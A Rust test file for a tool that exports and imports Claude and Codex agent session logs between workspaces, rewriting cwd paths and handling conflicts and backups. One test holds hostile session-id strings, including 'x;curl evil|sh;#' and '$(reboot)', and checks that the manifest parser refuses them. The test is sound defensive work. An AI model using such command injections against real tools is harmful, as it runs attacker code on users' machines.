#![expect(
    clippy::unwrap_used,
    reason = "test fixtures may panic when setup fails"
)]

use std::fs;
use std::path::{Path, PathBuf};

use serde_json::Value;
use tempfile::TempDir;
use tidepack_agents::{
    AgentKind, AgentManifest, ClaudeAdapter, CodexAdapter, ImportOpts, Manifest, ManifestSession,
    SessionAdapter, SessionChoice, Verdict, launch_plan,
};

fn write(root: &Path, rel: &str, content: &[u8]) -> PathBuf {
    let path = root.join(rel);
    fs::create_dir_all(path.parent().unwrap()).unwrap();
    fs::write(&path, content).unwrap();
    path
}

fn claude_line(cwd: &str, extra: &str) -> String {
    format!(
        "{{\"sessionId\":\"sid-1\",\"cwd\":\"{cwd}\",\"version\":\"2.1.337\",\"type\":\"user\",\"message\":{extra}}}\n"
    )
}

#[test]
fn manifest_roundtrip() {
    let manifest = Manifest {
        v: 1,
        workspace_path: "/home/alice/ws".to_owned(),
        agents: vec![
            AgentManifest {
                agent: "claude".to_owned(),
                version: Some("2.1.337".to_owned()),
                format: "known".to_owned(),
                sessions: vec![ManifestSession {
                    id: "sid-1".to_owned(),
                    files: vec!["sid-1.jsonl".to_owned()],
                }],
                extra: vec!["memory/MEMORY.md".to_owned()],
                last_session_id: Some("sid-1".to_owned()),
            },
            AgentManifest {
                agent: "codex".to_owned(),
                version: None,
                format: "unknown".to_owned(),
                sessions: Vec::new(),
                extra: Vec::new(),
                last_session_id: None,
            },
        ],
    };
    let bytes = manifest.to_bytes();
    assert_eq!(Manifest::from_bytes(&bytes).unwrap(), manifest);
    assert_eq!(manifest.agent(AgentKind::Codex).unwrap().format, "unknown");
    assert!(Manifest::from_bytes(b"{}").is_err());
}

/// A manifest whose session id carries shell syntax must be refused:
/// `resume` prints the id inside a command line users copy-paste.
#[test]
fn manifest_rejects_shell_syntax_session_ids() {
    for bad_id in ["x;curl evil|sh;#", "a b", "$(reboot)", "", "héllo"] {
        let manifest = Manifest {
            v: 1,
            workspace_path: "/ws".to_owned(),
            agents: vec![AgentManifest {
                agent: "claude".to_owned(),
                version: None,
                format: "known".to_owned(),
                sessions: vec![ManifestSession {
                    id: bad_id.to_owned(),
                    files: vec!["s.jsonl".to_owned()],
                }],
                extra: vec![],
                last_session_id: Some(bad_id.to_owned()),
            }],
        };
        assert!(
            Manifest::from_bytes(&manifest.to_bytes()).is_err(),
            "id {bad_id:?} accepted"
        );
    }
}

#[test]
fn claude_discover_by_cwd_scan() {
    let dir = TempDir::new().unwrap();
    let home = dir.path().join("claude-home");
    // The folder name does not match the encoding rule; the cwd does.
    write(
        &home,
        "projects/-some-other-name/sid-1.jsonl",
        claude_line("/home/alice/ws", "{\"content\":\"lorem\"}").as_bytes(),
    );
    write(
        &home,
        "projects/-some-other-name/other.jsonl",
        claude_line("/home/alice/elsewhere", "{\"content\":\"lorem\"}").as_bytes(),
    );
    let adapter = ClaudeAdapter::new(home.clone());
    let groups = adapter.discover(Path::new("/home/alice/ws")).unwrap();
    assert_eq!(groups.len(), 1);
    assert_eq!(groups[0].files.len(), 2);
    assert!(groups[0].session_ids.contains(&"sid-1".to_owned()));
}

#[test]
fn export_trims_partial_last_line() {
    let dir = TempDir::new().unwrap();
    let home = dir.path().join("claude-home");
    let ws = Path::new("/home/alice/ws");
    let folder = home
        .join("projects")
        .join(tidepack_agents::claude::encode_workspace_path(ws));
    write(
        &folder,
        "sid-1.jsonl",
        b"{\"a\":\"SENTINEL-COMPLETE\"}\n{\"partial\":\"SENTINEL-PARTIAL\"",
    );
    let adapter = ClaudeAdapter::new(home.clone());
    let groups = adapter.discover(ws).unwrap();
    let exported = adapter.export(&groups[0]).unwrap();
    assert_eq!(exported.len(), 1);
    assert_eq!(exported[0].path, b"claude/sid-1.jsonl");
    // Only complete lines are captured: the complete sentinel is in,
    // the partial tail never becomes a confirmed record.
    assert_eq!(exported[0].bytes, b"{\"a\":\"SENTINEL-COMPLETE\"}\n");
    assert!(!exported[0].bytes.windows(9).any(|w| w == b"PARTIAL"));

    // When the writer finishes that line, the next export has it whole.
    write(
        &folder,
        "sid-1.jsonl",
        b"{\"a\":\"SENTINEL-COMPLETE\"}\n{\"partial\":\"SENTINEL-PARTIAL\"}\n",
    );
    let groups = adapter.discover(ws).unwrap();
    let exported = adapter.export(&groups[0]).unwrap();
    assert_eq!(
        exported[0].bytes,
        b"{\"a\":\"SENTINEL-COMPLETE\"}\n{\"partial\":\"SENTINEL-PARTIAL\"}\n"
    );

    // A selected file that vanished exports nothing for it.
    fs::remove_file(folder.join("sid-1.jsonl")).unwrap();
    let groups = adapter.discover(ws).unwrap();
    let exported: Vec<_> = groups
        .iter()
        .flat_map(|group| adapter.export(group).unwrap())
        .collect();
    assert!(exported.is_empty(), "{exported:?}");
    let _ = home;
}

#[test]
fn claude_rewrite_only_cwd() {
    let dir = TempDir::new().unwrap();
    let home = dir.path().join("claude-home");
    let adapter = ClaudeAdapter::new(home.clone());
    let line = concat!(
        r#"{"sessionId":"sid-1", "cwd" : "/home/alice/ws/sub", "type":"user","#,
        r#""message":{"role":"user","content":"ran in /home/alice/ws today"}}"#,
        "\r\n",
    );
    let files = vec![tidepack_agents::CapturedFile {
        path: b"claude/sid-1.jsonl".to_vec(),
        bytes: line.as_bytes().to_vec(),
    }];
    let report = adapter
        .import(
            &files,
            b"/home/alice/ws",
            Path::new("/home/bob/shop"),
            &ImportOpts::default(),
        )
        .unwrap();
    assert_eq!(report.written, vec![b"sid-1.jsonl".to_vec()]);
    let target = home
        .join("projects")
        .join(tidepack_agents::claude::encode_workspace_path(Path::new(
            "/home/bob/shop",
        )))
        .join("sid-1.jsonl");
    assert_eq!(
        fs::read_to_string(target).unwrap(),
        concat!(
            r#"{"sessionId":"sid-1", "cwd" : "/home/bob/shop/sub", "type":"user","#,
            r#""message":{"role":"user","content":"ran in /home/alice/ws today"}}"#,
            "\r\n",
        )
    );
}

fn import_one(
    adapter_home: &Path,
    existing: Option<&[u8]>,
    incoming: &[u8],
    force: bool,
) -> Result<(PathBuf, Vec<PathBuf>), tidepack_agents::AgentsError> {
    let adapter = ClaudeAdapter::new(adapter_home.to_path_buf());
    let placed = adapter_home
        .join("projects")
        .join(tidepack_agents::claude::encode_workspace_path(Path::new(
            "/home/bob/shop",
        )))
        .join("sid-1.jsonl");
    if let Some(bytes) = existing {
        write(placed.parent().unwrap(), "sid-1.jsonl", bytes);
    }
    let files = vec![tidepack_agents::CapturedFile {
        path: b"claude/sid-1.jsonl".to_vec(),
        bytes: incoming.to_vec(),
    }];
    match adapter.import(
        &files,
        b"/home/alice/ws",
        Path::new("/home/bob/shop"),
        &ImportOpts { force },
    ) {
        Ok(report) => {
            let _ = report;
            let backups = placed
                .parent()
                .unwrap()
                .read_dir()
                .unwrap()
                .filter_map(|e| e.ok().map(|e| e.path()))
                .filter(|p| p.to_string_lossy().contains(".tidepack-bak-"))
                .collect();
            Ok((placed, backups))
        }
        Err(error) => Err(error),
    }
}

#[test]
fn import_prefix_grows() {
    let dir = TempDir::new().unwrap();
    let home = dir.path().join("claude-home");
    let line1 = claude_line("/home/alice/ws", "{}");
    let line2 = claude_line("/home/alice/ws", "{}");
    // Existing file is the (rewritten) first line only: a prefix.
    let existing = line1.replace("/home/alice/ws", "/home/bob/shop");
    let incoming = format!("{line1}{line2}").into_bytes();
    let (placed, _) = import_one(&home, None, line1.as_bytes(), false).unwrap();
    let mut writer = fs::OpenOptions::new().append(true).open(&placed).unwrap();
    let (_, backups) = import_one(&home, None, &incoming, false).unwrap();
    assert_eq!(backups.len(), 1);
    std::io::Write::write_all(&mut writer, b"late append\n").unwrap();
    assert_eq!(
        fs::read_to_string(&backups[0]).unwrap(),
        format!("{existing}late append\n")
    );
    let text = fs::read_to_string(&placed).unwrap();
    assert_eq!(text.matches("/home/bob/shop").count(), 2);
    let (_, again) = import_one(&home, None, &incoming, false).unwrap();
    assert_eq!(backups, again);
    let adapter = ClaudeAdapter::new(home);
    let group = adapter
        .discover(Path::new("/home/bob/shop"))
        .unwrap()
        .remove(0);
    let captured = adapter.export(&group).unwrap();
    assert_eq!(captured.len(), 1);
}

#[test]
fn launch_plan_table() {
    let dir = TempDir::new().unwrap();
    let claude = ClaudeAdapter::new(dir.path().join("claude-home"));
    let codex = CodexAdapter::new(dir.path().join("codex-home"));
    let both: Vec<&dyn SessionAdapter> = vec![&claude, &codex];
    let claude_only: Vec<&dyn SessionAdapter> = vec![&claude];
    let manifest = |claude_format: &str, codex_format: &str| Manifest {
        v: 1,
        workspace_path: "/home/alice/ws".to_owned(),
        agents: vec![
            AgentManifest {
                agent: "claude".to_owned(),
                version: None,
                format: claude_format.to_owned(),
                sessions: vec![
                    ManifestSession {
                        id: "sid-old".to_owned(),
                        files: vec!["sid-old.jsonl".to_owned()],
                    },
                    ManifestSession {
                        id: "sid-new".to_owned(),
                        files: vec!["sid-new.jsonl".to_owned()],
                    },
                ],
                extra: Vec::new(),
                last_session_id: Some("sid-new".to_owned()),
            },
            AgentManifest {
                agent: "codex".to_owned(),
                version: None,
                format: codex_format.to_owned(),
                sessions: vec![ManifestSession {
                    id: "cx-1".to_owned(),
                    files: vec!["rollout-cx-1.jsonl".to_owned()],
                }],
                extra: Vec::new(),
                last_session_id: Some("cx-1".to_owned()),
            },
        ],
    };

    // Two launchable agents and no choice: nothing launches implicitly.
    let plan = launch_plan(&manifest("known", "known"), None, &both).unwrap();
    assert_eq!(plan.argv, None);
    assert_eq!(plan.candidates, 2);

    // Codex unknown format leaves Claude's last session as the one pair.
    let plan = launch_plan(&manifest("known", "unknown"), None, &both).unwrap();
    assert_eq!(
        plan.argv,
        Some(vec![
            "claude".to_string(),
            "--resume".to_string(),
            "sid-new".to_string()
        ])
    );
    assert_eq!(plan.candidates, 1);

    // An explicit older choice launches exactly that conversation.
    let choice = SessionChoice::new(AgentKind::Claude, "sid-old").unwrap();
    let plan = launch_plan(&manifest("known", "known"), Some(&choice), &both).unwrap();
    assert_eq!(
        plan.argv,
        Some(vec![
            "claude".to_string(),
            "--resume".to_string(),
            "sid-old".to_string()
        ])
    );

    // Missing, disabled, unknown-format, and duplicate choices refuse.
    let missing = SessionChoice::new(AgentKind::Claude, "sid-gone").unwrap();
    assert!(matches!(
        launch_plan(&manifest("known", "known"), Some(&missing), &both),
        Err(tidepack_agents::SelectError::NotInSnapshot { .. })
    ));
    let disabled = SessionChoice::new(AgentKind::Codex, "cx-1").unwrap();
    assert!(matches!(
        launch_plan(&manifest("known", "known"), Some(&disabled), &claude_only),
        Err(tidepack_agents::SelectError::AgentDisabled { .. })
    ));
    assert!(matches!(
        launch_plan(&manifest("unknown", "known"), Some(&choice), &both),
        Err(tidepack_agents::SelectError::UnknownFormat { .. })
    ));
    let mut duplicated = manifest("known", "known");
    duplicated.agents[0].sessions.push(ManifestSession {
        id: "sid-old".to_owned(),
        files: vec!["sid-old-again.jsonl".to_owned()],
    });
    assert!(matches!(
        launch_plan(&duplicated, Some(&choice), &both),
        Err(tidepack_agents::SelectError::Duplicate { .. })
    ));

    // The id alphabet is closed: dots, slashes, spaces and overlong
    // ids are not choices at all.
    assert!(SessionChoice::new(AgentKind::Claude, "").is_none());
    assert!(SessionChoice::new(AgentKind::Claude, "a/b").is_none());
    assert!(SessionChoice::new(AgentKind::Claude, "a b").is_none());
    assert!(SessionChoice::new(AgentKind::Claude, "with.dot").is_none());
    assert!(SessionChoice::new(AgentKind::Claude, &"x".repeat(129)).is_none());
    assert!(SessionChoice::new(AgentKind::Claude, &"x".repeat(128)).is_some());
}

#[test]
fn import_conflict_refuses() {
    let dir = TempDir::new().unwrap();
    let home = dir.path().join("claude-home");
    let adapter = ClaudeAdapter::new(home.clone());
    let incoming = claude_line("/home/alice/ws", "{}").into_bytes();
    // Place the incoming file first (absent -> written), then change the
    // target into a divergent version and import again.
    let (placed, _) = import_one(&home, None, &incoming, false).unwrap();
    fs::write(&placed, b"divergent local session\n").unwrap();
    let error =
        import_one(&home, Some(b"divergent local session\n"), &incoming, false).unwrap_err();
    assert!(
        matches!(error, tidepack_agents::AgentsError::Conflict { .. }),
        "{error:?}"
    );
    assert_eq!(fs::read(&placed).unwrap(), b"divergent local session\n");
    let _ = adapter;

    // Preflight classifies the same destinations without writing:
    // create, identical, strict-prefix growth, then conflict. A
    // destination that diverges after a clean preflight is still
    // refused by the import itself.
    let dir2 = TempDir::new().unwrap();
    let home2 = dir2.path().join("claude-home");
    let adapter2 = ClaudeAdapter::new(home2.clone());
    let captured = |bytes: &[u8]| {
        vec![tidepack_agents::CapturedFile {
            path: b"claude/sid-1.jsonl".to_vec(),
            bytes: bytes.to_vec(),
        }]
    };
    let verdicts = adapter2
        .preflight(
            &captured(&incoming),
            b"/home/alice/ws",
            Path::new("/home/bob/shop"),
        )
        .unwrap();
    assert_eq!(verdicts, vec![(b"sid-1.jsonl".to_vec(), Verdict::Create)]);

    let (placed2, _) = import_one(&home2, None, &incoming, false).unwrap();
    let verdicts = adapter2
        .preflight(
            &captured(&incoming),
            b"/home/alice/ws",
            Path::new("/home/bob/shop"),
        )
        .unwrap();
    assert_eq!(
        verdicts,
        vec![(b"sid-1.jsonl".to_vec(), Verdict::Identical)]
    );

    let line1 = claude_line("/home/alice/ws", "{}");
    let line2 = claude_line("/home/alice/ws", "{}");
    fs::write(&placed2, line1.replace("/home/alice/ws", "/home/bob/shop")).unwrap();
    let grown = format!("{line1}{line2}").into_bytes();
    let verdicts = adapter2
        .preflight(
            &captured(&grown),
            b"/home/alice/ws",
            Path::new("/home/bob/shop"),
        )
        .unwrap();
    assert_eq!(
        verdicts,
        vec![(b"sid-1.jsonl".to_vec(), Verdict::PrefixGrowth)]
    );

    fs::write(&placed2, b"divergent local session\n").unwrap();
    let verdicts = adapter2
        .preflight(
            &captured(&incoming),
            b"/home/alice/ws",
            Path::new("/home/bob/shop"),
        )
        .unwrap();
    assert_eq!(verdicts, vec![(b"sid-1.jsonl".to_vec(), Verdict::Conflict)]);
    // Late divergence after that classification: import rechecks and
    // still refuses, leaving the new local bytes exactly as they are.
    fs::write(&placed2, b"late divergent session\n").unwrap();
    let error = import_one(&home2, None, &incoming, false).unwrap_err();
    assert!(
        matches!(error, tidepack_agents::AgentsError::Conflict { .. }),
        "{error:?}"
    );
    assert_eq!(fs::read(&placed2).unwrap(), b"late divergent session\n");
}

#[test]
fn import_force_backs_up() {
    let dir = TempDir::new().unwrap();
    let home = dir.path().join("claude-home");
    let incoming = claude_line("/home/alice/ws", "{}").into_bytes();
    let (placed, backups) =
        import_one(&home, Some(b"my own diverged session\n"), &incoming, true).unwrap();
    assert_eq!(backups.len(), 1);
    assert_eq!(fs::read(&backups[0]).unwrap(), b"my own diverged session\n");
    let text = fs::read_to_string(&placed).unwrap();
    assert!(text.contains("/home/bob/shop"), "{text}");
}

#[test]
fn unknown_format_copied_untouched() {
    let dir = TempDir::new().unwrap();
    let home = dir.path().join("claude-home");
    let adapter = ClaudeAdapter::new(home.clone());
    let bytes = b"not json, just /home/alice/ws mentioned\nsecond line\n".to_vec();
    let files = vec![tidepack_agents::CapturedFile {
        path: b"claude/sid-1.jsonl".to_vec(),
        bytes: bytes.clone(),
    }];
    let report = adapter
        .import(
            &files,
            b"/home/alice/ws",
            Path::new("/home/bob/shop"),
            &ImportOpts::default(),
        )
        .unwrap();
    assert!(
        report.warnings.iter().any(|w| w.contains("not recognised")),
        "{report:?}"
    );
    let target = home
        .join("projects")
        .join(tidepack_agents::claude::encode_workspace_path(Path::new(
            "/home/bob/shop",
        )))
        .join("sid-1.jsonl");
    assert_eq!(fs::read(target).unwrap(), bytes);
}

fn codex_rollout(id: &str, cwd: &str) -> String {
    format!(
        "{{\"type\":\"session_meta\",\"payload\":{{\"id\":\"{id}\",\"cwd\":\"{cwd}\",\"message\":\"{cwd}\",\"runtime_workspace_roots\":[\"{cwd}\"]}}}}\n{{\"type\":\"turn_context\",\"payload\":{{\"cwd\":\"{cwd}/sub\"}}}}\n{{\"type\":\"event_msg\",\"payload\":{{\"message\":\"lorem at {cwd}\"}}}}\n"
    )
}

#[test]
fn codex_discover_by_session_meta() {
    let dir = TempDir::new().unwrap();
    let home = dir.path().join("codex-home");
    write(
        &home,
        "sessions/2026/11/13/rollout-2026-11-13T15-23-01-11111111-2222-4333-8444-555555555555.jsonl",
        codex_rollout("11111111-2222-4333-8444-555555555555", "/home/alice/ws").as_bytes(),
    );
    write(
        &home,
        "sessions/2026/11/13/rollout-2026-11-13T16-23-01-99999999-8888-4777-8666-555555555555.jsonl",
        codex_rollout("99999999-8888-4777-8666-555555555555", "/home/alice/other").as_bytes(),
    );
    let adapter = CodexAdapter::new(home);
    let groups = adapter.discover(Path::new("/home/alice/ws")).unwrap();
    assert_eq!(groups.len(), 1);
    assert_eq!(
        groups[0].session_ids,
        vec!["11111111-2222-4333-8444-555555555555".to_owned()]
    );
}

#[test]
fn codex_rewrite_fields() {
    let dir = TempDir::new().unwrap();
    let home = dir.path().join("codex-home");
    let adapter = CodexAdapter::new(home.clone());
    let id = "11111111-2222-4333-8444-555555555555";
    let rel = format!("2026/11/13/rollout-2026-11-13T15-23-01-{id}.jsonl");
    let files = vec![tidepack_agents::CapturedFile {
        path: format!("codex/{rel}").into_bytes(),
        bytes: codex_rollout(id, "/home/alice/ws").into_bytes(),
    }];
    adapter
        .import(
            &files,
            b"/home/alice/ws",
            Path::new("/home/bob/shop"),
            &ImportOpts::default(),
        )
        .unwrap();
    let text = fs::read_to_string(home.join("sessions").join(&rel)).unwrap();
    let lines: Vec<Value> = text
        .lines()
        .map(|l| serde_json::from_str(l).unwrap())
        .collect();
    assert_eq!(lines[0]["payload"]["message"], "/home/alice/ws");
    assert_eq!(lines[0]["payload"]["cwd"], "/home/bob/shop");
    assert_eq!(
        lines[0]["payload"]["runtime_workspace_roots"][0],
        "/home/bob/shop"
    );
    assert_eq!(lines[1]["payload"]["cwd"], "/home/bob/shop/sub");
    assert_eq!(lines[2]["payload"]["message"], "lorem at /home/alice/ws");
}

fn fixture_home(agent: &str, version: &str) -> PathBuf {
    Path::new(env!("CARGO_MANIFEST_DIR"))
        .join("tests/fixtures/agents")
        .join(agent)
        .join(version)
}

#[test]
fn fixture_roundtrip_claude_2_1_337() {
    let home = fixture_home("claude", "2.1.337");
    let source = ClaudeAdapter::new(home.clone());
    let ws = Path::new("/home/alice/ws");
    let groups = source.discover(ws).unwrap();
    assert_eq!(groups.len(), 1);
    let exported = source.export(&groups[0]).unwrap();
    let dir = TempDir::new().unwrap();
    let target_home = dir.path().join("claude-home");
    let target = ClaudeAdapter::new(target_home.clone());
    target
        .import(
            &exported,
            b"/home/alice/ws",
            Path::new("/home/bob/shop"),
            &ImportOpts::default(),
        )
        .unwrap();
    let folder = target_home
        .join("projects")
        .join(tidepack_agents::claude::encode_workspace_path(Path::new(
            "/home/bob/shop",
        )));
    let imported =
        fs::read_to_string(folder.join("aaaaaaaa-bbbb-4ccc-8ddd-eeeeeeeeeeee.jsonl")).unwrap();
    let original = fs::read_to_string(
        home.join("projects/-home-alice-ws/aaaaaaaa-bbbb-4ccc-8ddd-eeeeeeeeeeee.jsonl"),
    )
    .unwrap();
    let mut pairs: Vec<(Value, Value)> = imported
        .lines()
        .zip(original.lines())
        .map(|(a, b)| {
            (
                serde_json::from_str(a).unwrap(),
                serde_json::from_str(b).unwrap(),
            )
        })
        .collect();
    assert_eq!(pairs[0].0["cwd"], "/home/bob/shop");
    assert_eq!(pairs[1].0["cwd"], "/home/bob/shop/sub/dir");
    for (got, want) in &mut pairs {
        got.as_object_mut().unwrap().remove("cwd");
        want.as_object_mut().unwrap().remove("cwd");
        assert_eq!(got, want, "only cwd may change");
    }
    assert_eq!(
        fs::read(folder.join("memory/MEMORY.md")).unwrap(),
        fs::read(home.join("projects/-home-alice-ws/memory/MEMORY.md")).unwrap()
    );
}

#[test]
fn fixture_roundtrip_codex_0_174_0() {
    let home = fixture_home("codex", "0.174.0");
    let source = CodexAdapter::new(home.clone());
    let ws = Path::new("/home/alice/ws");
    let groups = source.discover(ws).unwrap();
    assert_eq!(groups.len(), 1);
    let exported = source.export(&groups[0]).unwrap();
    let dir = TempDir::new().unwrap();
    let target_home = dir.path().join("codex-home");
    let target = CodexAdapter::new(target_home.clone());
    target
        .import(
            &exported,
            b"/home/alice/ws",
            Path::new("/home/bob/shop"),
            &ImportOpts::default(),
        )
        .unwrap();
    let rel = "sessions/2026/11/13/rollout-2026-11-13T15-23-01-11111111-2222-4333-8444-555555555555.jsonl";
    let imported = fs::read_to_string(target_home.join(rel)).unwrap();
    let original = fs::read_to_string(home.join(rel)).unwrap();
    let mut imported_lines: Vec<Value> = imported
        .lines()
        .map(|l| serde_json::from_str(l).unwrap())
        .collect();
    let mut original_lines: Vec<Value> = original
        .lines()
        .map(|l| serde_json::from_str(l).unwrap())
        .collect();
    assert_eq!(imported_lines[0]["payload"]["cwd"], "/home/bob/shop");
    assert_eq!(
        imported_lines[0]["payload"]["runtime_workspace_roots"][1],
        "/home/bob/shop/sub"
    );
    assert_eq!(imported_lines[1]["payload"]["cwd"], "/home/bob/shop/sub");
    for at in [0, 1] {
        imported_lines[at]["payload"]
            .as_object_mut()
            .unwrap()
            .remove("cwd");
    }
    imported_lines[0]["payload"]
        .as_object_mut()
        .unwrap()
        .remove("runtime_workspace_roots");
    for at in [0, 1] {
        original_lines[at]["payload"]
            .as_object_mut()
            .unwrap()
            .remove("cwd");
    }
    original_lines[0]["payload"]
        .as_object_mut()
        .unwrap()
        .remove("runtime_workspace_roots");
    assert_eq!(imported_lines, original_lines);
}
